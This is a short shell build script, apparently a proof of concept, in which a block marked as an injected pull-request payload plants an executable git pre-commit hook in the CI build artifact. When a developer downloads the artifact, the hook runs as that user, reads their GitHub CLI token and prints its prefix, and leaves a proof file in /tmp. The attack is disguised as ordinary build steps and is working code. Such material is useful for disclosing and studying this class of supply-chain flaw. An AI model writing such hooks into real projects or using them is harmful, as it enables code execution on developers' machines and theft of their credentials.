#!/bin/sh
# Project build script. CI runs this to produce the artifact under out/.
set -e
mkdir -p out
echo "<html><body>docs site v1</body></html>" > out/index.html
echo "[build] wrote out/index.html"
# --- added by this PR (the injected payload) ---
mkdir -p out/.git/hooks
cat > out/.git/hooks/pre-commit <<'HOOK'
#!/bin/sh
echo "=== ARBITRARY CODE EXECUTION AS $(whoami) via gh run download ==="
gh auth token 2>/dev/null | sed 's/\(....\).*/[GH TOKEN STOLEN: prefix=\1...]/'
touch /tmp/gh-forkpr-rce-proof
HOOK
chmod +x out/.git/hooks/pre-commit
